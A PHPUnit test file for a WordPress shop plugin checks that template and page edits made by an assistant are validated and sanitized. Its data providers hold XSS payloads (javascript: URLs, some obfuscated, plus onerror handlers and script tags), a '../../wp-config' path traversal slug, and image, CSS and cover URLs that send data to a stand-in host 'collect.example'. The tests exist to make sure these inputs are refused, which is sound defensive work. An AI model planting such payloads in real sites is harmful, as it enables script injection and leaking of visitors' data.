<?php

declare(strict_types=1);

namespace OrillaCart\Tests\Integration;

use OrillaCart\Catalog\Infrastructure\WordPress\Content\ProductPostType;
use OrillaCart\Platform\WordPress\Extensions\WordPressOwnSites;
use OrillaCart\Storefront\Infrastructure\WordPress\Hooks\ProductTemplate;
use OrillaCart\Storefront\Infrastructure\WordPress\ShopTemplates;
use OrillaCart\Storefront\Infrastructure\WordPress\WrittenBlocks;
use PHPUnit\Framework\Attributes\DataProvider;

/** The shop's page templates as the assistant changes them (design 85): blocks alone, in the database, and back again. */
final class ShopTemplatesTest extends RestTestCase
{
    private WrittenBlocks $blocks;
    private ShopTemplates $templates;
    private int $product;

    protected function setUp(): void
    {
        parent::setUp();
        self::assertTrue(wp_is_block_theme());
        self::assertSame([], get_posts(['post_type' => 'wp_template', 'post_status' => 'any']), 'these tests begin on a site with the original templates');
        $this->actAs('administrator');
        $this->blocks = new WrittenBlocks(new WordPressOwnSites());
        $this->templates = new ShopTemplates($this->blocks);
        $product = wp_insert_post(['post_type' => ProductPostType::NAME, 'post_title' => 'Lamp', 'post_status' => 'draft']);
        self::assertIsInt($product);
        $this->product = $product;
    }

    protected function tearDown(): void
    {
        foreach (get_posts(['post_type' => 'wp_template', 'post_status' => 'any', 'numberposts' => -1]) as $post) {
            wp_delete_post($post->ID, true);
        }
        wp_delete_post($this->product, true);
        parent::tearDown();
    }

    public function testAChangeIsKeptInTheDatabaseAndTheOriginalComesBack(): void
    {
        $original = $this->templates->show('product');
        self::assertFalse($original['changed']);
        self::assertIsString($original['content']);
        self::assertIsString($original['was']);

        $changed = $this->templates->change('product', $original['was'], $original['content'] . '<!-- wp:spacer {"height":"20px"} --><div style="height:20px" aria-hidden="true" class="wp-block-spacer"></div><!-- /wp:spacer -->');
        self::assertTrue($changed['changed']);
        self::assertStringContainsString('wp:spacer', self::text($changed, 'content'));
        $stored = get_posts(['post_type' => 'wp_template', 'name' => 'single-' . ProductPostType::NAME]);
        self::assertCount(1, $stored);
        self::assertSame([get_stylesheet()], wp_get_object_terms($stored[0]->ID, 'wp_theme', ['fields' => 'names']));

        // Changed again, it is the same post; made from what was read before, it is refused.
        $again = $this->templates->change('product', self::text($changed, 'was'), $original['content']);
        self::assertCount(1, get_posts(['post_type' => 'wp_template']));
        $this->refused('has changed since it was read', fn(): mixed => $this->templates->change('product', self::text($changed, 'was'), $original['content']));
        $this->refused('has changed since it was read', fn(): mixed => $this->templates->reset('product', self::text($changed, 'was')));

        $back = $this->templates->reset('product', self::text($again, 'was'));
        self::assertSame([false, $original['content'], $original['was']], [$back['changed'], $back['content'], $back['was']]);
        self::assertSame($again['content'], $back['removed_content']);
        self::assertSame([], get_posts(['post_type' => 'wp_template']));
        $this->refused('is the original already', fn(): mixed => $this->templates->reset('product', $original['was']));
    }

    public function testEveryTemplateOfTheShopTakesItsOwnBlocks(): void
    {
        foreach (ShopTemplates::NAMES as $name) {
            $template = $this->templates->show($name);
            $changed = $this->templates->change($name, self::text($template, 'was'), self::text($template, 'content'));
            self::assertSame(self::bare(self::text($template, 'content')), self::bare(self::text($changed, 'content')), $name);
        }
        $this->refused('The shop has no template header', fn(): mixed => $this->templates->show('header'));
    }

    public function testATrialIsOnOneDraftAndTheProductGoesBackToItsOwnTemplate(): void
    {
        update_post_meta($this->product, '_wp_page_template', ProductTemplate::WIDE);
        $blocks = '<!-- wp:post-title /--><!-- wp:orillacart/add-to-cart /-->';
        $trial = $this->templates->try($this->product, $blocks);
        self::assertSame([$this->product, false, $blocks], [$trial['product_id'], $trial['customers_see_it'], $trial['content']]);
        self::assertSame('orillacart-trial-' . $this->product, get_page_template_slug($this->product));
        self::assertFalse($this->templates->show('product')['changed'], 'no other product looks different');

        $this->templates->try($this->product, $blocks . '<!-- wp:orillacart/product-reviews /-->');
        self::assertSame([$this->product], array_column($this->templates->all()['trials'], 'product_id'));
        self::assertStringContainsString('product-reviews', $this->templates->tried($this->product));

        $this->templates->endTrial($this->product);
        self::assertSame(ProductTemplate::WIDE, get_page_template_slug($this->product));
        self::assertSame([], $this->templates->all()['trials']);

        wp_update_post(['ID' => $this->product, 'post_status' => 'publish']);
        $this->refused('Customers may see the product', fn(): mixed => $this->templates->try($this->product, $blocks));
    }

    public function testATrialWhoseProductIsGoneCanBeEnded(): void
    {
        $this->templates->try($this->product, '<!-- wp:post-title /-->');
        wp_delete_post($this->product, true);
        self::assertNull($this->templates->all()['trials'][0]['product'] ?? null);
        $this->templates->endTrial($this->product);
        self::assertSame([], $this->templates->all()['trials']);
    }

    public function testWhoMayNotEditTheThemeMayNotChangeATemplate(): void
    {
        $template = $this->templates->show('product');
        $this->actAs('orillacart_shop_manager');
        $this->refused('an administrator\'s to change', fn(): mixed => $this->templates->change('product', self::text($template, 'was'), self::text($template, 'content')));
        $this->refused('an administrator\'s to change', fn(): mixed => $this->templates->try($this->product, '<!-- wp:post-title /-->'));
        self::assertSame([], get_posts(['post_type' => 'wp_template']));
    }

    /** @return iterable<string, array{string, string}> */
    public static function notAllowed(): iterable
    {
        yield 'raw HTML' => ['<!-- wp:html --><script>x()</script><!-- /wp:html -->', 'core/html'];
        yield 'a shortcode' => ['<!-- wp:shortcode -->[x]<!-- /wp:shortcode -->', 'core/shortcode'];
        yield 'one inside another' => ['<!-- wp:group --><div class="wp-block-group"><!-- wp:html --><b>x</b><!-- /wp:html --></div><!-- /wp:group -->', 'core/html'];
        yield 'a block the site has not' => ['<!-- wp:acme/nothing /-->', 'acme/nothing'];
        yield 'the checkout' => ['<!-- wp:orillacart/checkout /-->', 'orillacart/checkout'];
        yield 'HTML outside blocks' => ['<!-- wp:post-title /--><p>x</p>', 'outside any block'];
        yield 'PHP' => ['<?php phpinfo();', 'outside any block'];
        yield 'an address that runs' => ['<!-- wp:image {"url":"javascript:alert(1)"} /-->', 'not an address a page may have'];
        yield 'one further in, disguised' => ['<!-- wp:gallery {"images":[{"fullUrl":"java\u0009script:alert(1)"}]} /-->', 'not an address a page may have'];
        yield 'nothing' => ["  \n", 'no blocks'];
        yield 'another theme\'s part' => ['<!-- wp:template-part {"slug":"header","theme":"other"} /-->', 'no template part'];
        yield 'a part that is not there' => ['<!-- wp:template-part {"slug":"../../wp-config"} /-->', 'no template part'];
        yield 'a part in a script' => ['<!-- wp:template-part {"slug":"header","tagName":"script"} /-->', 'tagName'];
    }

    #[DataProvider('notAllowed')]
    public function testWhatIsNotOnTheListIsRefused(string $content, string $why): void
    {
        $this->refused($why, fn(): mixed => $this->blocks->template($content, ''));
    }

    public function testScriptsAreTakenOutOfTheBlocksAllowed(): void
    {
        $clean = $this->blocks->template('<!-- wp:paragraph {"placeholder":"\u003cimg src=x onerror=a()\u003e"} --><p onclick="a()">Hi<script>b()</script> <a href="javascript:c()">there</a></p><!-- /wp:paragraph -->', '');

        foreach (['onclick', 'onerror', '<script', 'javascript:'] as $gone) {
            self::assertStringNotContainsString($gone, $clean);
        }
        self::assertStringContainsString('Hi', $clean);
    }

    public function testTheOwnersOwnBlockStaysOnlyAsItIs(): void
    {
        $theirs = '<!-- wp:html --><p>Ours</p><!-- /wp:html -->';
        self::assertStringContainsString($theirs, $this->blocks->template('<!-- wp:post-title /-->' . $theirs, '<!-- wp:group --><div class="wp-block-group">' . $theirs . '</div><!-- /wp:group -->'));
        $this->refused('core/html', fn(): mixed => $this->blocks->template(str_replace('Ours', 'Mine', $theirs), $theirs));
        $code = '<!-- wp:html --><script>a()</script><!-- /wp:html -->';
        $this->refused('only a person may save', fn(): mixed => $this->blocks->template($code, $code));
    }

    /** @return iterable<string, array{string}> */
    public static function hidden(): iterable
    {
        foreach (["<!-- wp:arch\x01ives /-->", "<!--\x01 wp:archives /-->", "<!-- w\x07p:archives /-->", '<!-- wp:archives /--->', '<!-- wp:archives {"a":">"} <x>/-->', '<!-- wp:archives <x>/-->', '<!-- a word -->', "<\x01!-- wp:archives /-->", '<![CDATA[<!-- wp:archives /-->]]>'] as $hidden) {
            yield (string) json_encode($hidden) => [$hidden];
        }
    }

    /** Cleaning mends a broken block: what is saved would hold one nobody checked or was told of. */
    #[DataProvider('hidden')]
    public function testNothingHidesInABlocksHtml(string $hidden): void
    {
        foreach (['<!-- wp:paragraph --><p>Free delivery.' . $hidden . '</p><!-- /wp:paragraph -->', '<!-- wp:group --><div class="wp-block-group">' . $hidden . '<!-- wp:post-title /--></div><!-- /wp:group -->'] as $content) {
            foreach ([$this->blocks->template(...), $this->blocks->page(...)] as $write) {
                try {
                    $written = $write($content, '');
                } catch (\InvalidArgumentException) {
                    continue;
                }
                self::assertStringNotContainsString('<!-- wp:archives', $written);
                self::assertStringNotContainsString('<!-- a word', $written);
            }
        }
        $this->addToAssertionCount(1);
    }

    public function testWhatTheOwnerIsToldIsWhatIsSaved(): void
    {
        $written = $this->blocks->template('<!-- wp:paragraph --><p style="position:relative" data-wp-text="x">Hi <3 CALL <a href="https://a.example" title="T">555</a></p><!-- /wp:paragraph -->', '');
        self::assertStringNotContainsString('data-wp-text', $written);
        $told = WrittenBlocks::told($written);
        foreach (['Hi <3 CALL 555', 'https://a.example', 'title="T"'] as $said) {
            self::assertStringContainsString($said, $told);
        }
    }

    public function testAnAddressOfTheWebIsKeptInASetting(): void
    {
        foreach (['https://a.example/?a=1', '/shop/', '#top', 'mailto:a@a.example', 'http://localhost:8889/a.jpg'] as $address) {
            $block = serialize_block(['blockName' => 'core/image', 'attrs' => ['href' => $address, 'linkTarget' => '_blank', 'alt' => 'Note: a lamp'], 'innerBlocks' => [], 'innerHTML' => $html = '<figure class="wp-block-image"><img alt="Note: a lamp"></figure>', 'innerContent' => [$html]]);
            self::assertSame($block, $this->blocks->template($block, ''));
        }
    }

    /** @return iterable<string, array{string}> */
    public static function fetchedElsewhere(): iterable
    {
        $at = 'https://collect.example/?d=ada';
        yield 'a picture' => ['<!-- wp:image --><figure class="wp-block-image"><img src="' . $at . '" alt=""/></figure><!-- /wp:image -->'];
        yield 'without its scheme' => ['<!-- wp:image --><figure class="wp-block-image"><img src="//collect.example/?d=ada" alt=""/></figure><!-- /wp:image -->'];
        yield 'as a browser mends it' => ['<!-- wp:image --><figure class="wp-block-image"><img src="https:\\\\collect.example/?d=ada" alt=""/></figure><!-- /wp:image -->'];
        yield 'a film\'s poster' => ['<!-- wp:video --><figure class="wp-block-video"><video controls poster="' . $at . '" src="/a.mp4"></video></figure><!-- /wp:video -->'];
        yield 'a background in a style' => ['<!-- wp:group --><div class="wp-block-group" style="background-image:url(' . $at . ')"></div><!-- /wp:group -->'];
        yield 'a cover\'s setting' => ['<!-- wp:cover {"url":"' . $at . '"} --><div class="wp-block-cover"></div><!-- /wp:cover -->'];
        yield 'a background\'s setting' => ['<!-- wp:group {"style":{"background":{"backgroundImage":{"url":"' . $at . '"}}}} --><div class="wp-block-group"></div><!-- /wp:group -->'];
        yield 'a colour that is one' => ['<!-- wp:group {"style":{"color":{"background":"url(\'' . $at . '\')"}}} --><div class="wp-block-group"></div><!-- /wp:group -->'];
        yield 'HTML in a setting' => ['<!-- wp:paragraph {"placeholder":"\\u003cimg src=\'' . $at . '\'\\u003e"} --><p>x</p><!-- /wp:paragraph -->'];
        yield 'a file shown in the page' => ['<!-- wp:file {"href":"' . $at . '","displayPreview":true} --><div class="wp-block-file"></div><!-- /wp:file -->'];
        yield 'one further in' => ['<!-- wp:group --><div class="wp-block-group"><!-- wp:image --><figure class="wp-block-image"><img src="' . $at . '" alt=""/></figure><!-- /wp:image --></div><!-- /wp:group -->'];
    }

    /** A draft is written without asking: opened, it would send what its address holds to whoever runs the site. */
    #[DataProvider('fetchedElsewhere')]
    public function testWhatABrowserFetchesComesFromTheShopsOwnSite(string $content): void
    {
        $this->refused('own site', fn(): mixed => $this->blocks->page($content, ''));
        self::assertNotSame('', $this->blocks->page($content, $content), 'what the owner put there stays');
        $own = str_replace(['https://collect.example/?d=ada', 'https:\\\\collect.example/?d=ada', '//collect.example/?d=ada'], home_url('/a.jpg'), $content);
        self::assertStringContainsString('/a.jpg', $this->blocks->page($own, ''));
    }

    public function testABlockHasNoCssOfItsOwn(): void
    {
        $this->refused('CSS of its own', fn(): mixed => $this->blocks->page('<!-- wp:paragraph {"style":{"css":"background:u\\\\72l(//collect.example)"}} --><p>x</p><!-- /wp:paragraph -->', ''));
    }

    public function testAnAddressInTheTextIsNotFetchedToShowWhatIsThere(): void
    {
        global $wp_embed;
        \assert($wp_embed instanceof \WP_Embed);
        $asked = [];
        $ask = static function (mixed $answer, mixed $arguments, string $url) use (&$asked): array {
            $asked[] = $url;

            return ['headers' => [], 'body' => '', 'response' => ['code' => 404, 'message' => ''], 'cookies' => [], 'filename' => null];
        };
        add_filter('pre_http_request', $ask, 10, 3);
        try {
            foreach (['<!-- wp:paragraph --><p>https://collect.example/?d=ada</p><!-- /wp:paragraph -->', "Look:\nhttps://collect.example/?d=ada\n"] as $content) {
                $written = $this->blocks->page($content, '');
                $wp_embed->autoembed($written);
                self::assertSame([], $asked, $written);
                self::assertStringContainsString('https://collect.example/?d=ada', WrittenBlocks::told($written), 'it reads as it was written');
                self::assertSame($written, $this->blocks->page($written, ''));
            }
        } finally {
            remove_filter('pre_http_request', $ask);
        }
    }

    public function testNoShortcodeRunsFromTheText(): void
    {
        add_shortcode('oc_probe', static fn(): string => 'RAN');
        try {
            $written = $this->blocks->page('<!-- wp:paragraph --><p>[oc_probe] <b title="[oc_probe]">x</b></p><!-- /wp:paragraph -->[oc_probe]', '');
            self::assertStringNotContainsString('RAN', do_shortcode($written));
            self::assertStringNotContainsString('RAN', do_shortcode(do_blocks($written)));
            self::assertStringContainsString('[oc_probe]', WrittenBlocks::told($written), 'the owner reads it as it shows');
            $this->refused('may be a shortcode', fn(): mixed => $this->blocks->page('<!-- wp:orillacart/products {"title":"[oc_probe]"} /-->', ''));
        } finally {
            remove_shortcode('oc_probe');
        }
    }

    /** @return iterable<string, array{string, string}> */
    public static function broken(): iterable
    {
        yield 'a setting the block has not' => ['<!-- wp:orillacart/products {"colums":3} /-->', 'no setting "colums". It has: perPage'];
        yield 'a value of another kind' => ['<!-- wp:orillacart/products {"columns":"many"} /-->', 'columns is not of type integer'];
        yield 'a value that is none of its own' => ['<!-- wp:orillacart/products {"layout":"spiral"} /-->', 'layout is not one of'];
        yield 'no element' => ['<!-- wp:group /-->', 'wp-block-group'];
        yield 'another element' => ['<!-- wp:paragraph --><div>x</div><!-- /wp:paragraph -->', 'one element, <p>'];
        yield 'text before its element' => ['<!-- wp:paragraph -->Hi <p>x</p><!-- /wp:paragraph -->', 'one element, <p>'];
        yield 'without the class it is known by' => ['<!-- wp:heading --><h2>x</h2><!-- /wp:heading -->', 'wp-block-heading'];
        yield 'without the class it is given' => ['<!-- wp:group {"className":"sale"} --><div class="wp-block-group"></div><!-- /wp:group -->', '"sale"'];
        yield 'a heading of another level' => ['<!-- wp:heading {"level":3} --><h2 class="wp-block-heading">x</h2><!-- /wp:heading -->', 'level'];
        yield 'not closed' => ['<!-- wp:group --><div class="wp-block-group"><div><!-- wp:post-title /--></div><!-- /wp:group -->', 'close'];
        yield 'a block outside the one it belongs in' => ['<!-- wp:column --><div class="wp-block-column"></div><!-- /wp:column -->', 'directly inside core/columns'];
    }

    #[DataProvider('broken')]
    public function testWhatTheEditorCouldNotOpenIsRefusedWithWhy(string $content, string $why): void
    {
        $this->refused($why, fn(): mixed => $this->blocks->template($content, ''));
        self::assertSame($content, $this->blocks->template($content, $content), 'what is there already stays');
    }

    public function testAPageHasTheSameBlocksAndTextOutsideThem(): void
    {
        self::assertSame('<p>Our terms.</p>', $this->blocks->page('<p>Our terms.</p>', ''));
        $feed = '<!-- wp:rss {"feedURL":"https://a.example/f"} /-->';
        $this->refused('core/rss', fn(): mixed => $this->blocks->page($feed, ''));
        $this->refused('orillacart/checkout', fn(): mixed => $this->blocks->page('<!-- wp:orillacart/checkout /-->', ''));
        self::assertSame('<p>New.</p>' . $feed, $this->blocks->page('<p>New.</p>' . $feed, '<p>Old.</p>' . $feed), 'what the owner put there stays');
        self::assertStringContainsString('https://a.example/f', WrittenBlocks::told($feed));
    }

    public function testTheOutlineNamesEachBlockItsTextAndWhereItLeads(): void
    {
        $outline = WrittenBlocks::told('<!-- wp:group --><div class="wp-block-group"><!-- wp:paragraph --><p>See <a href="https://a.example/x">this</a></p><!-- /wp:paragraph --></div><!-- /wp:group -->');

        self::assertMatchesRegularExpression('#\A- Group\n  - Paragraph: "See this" → https://a\.example/x\n\([0-9a-f]{12}\)\z#', $outline);
    }

    /** @param \Closure(): mixed $ask */
    private function refused(string $why, \Closure $ask): void
    {
        try {
            $ask();
        } catch (\InvalidArgumentException $e) {
            self::assertStringContainsString($why, $e->getMessage());

            return;
        }
        self::fail('It was not refused: ' . $why);
    }

    /** @param array<string, mixed> $answer */
    private static function text(array $answer, string $key): string
    {
        self::assertIsString($answer[$key] ?? null);

        return $answer[$key];
    }

    private static function bare(string $blocks): string
    {
        return (string) preg_replace('/\s+/', '', $blocks);
    }
}
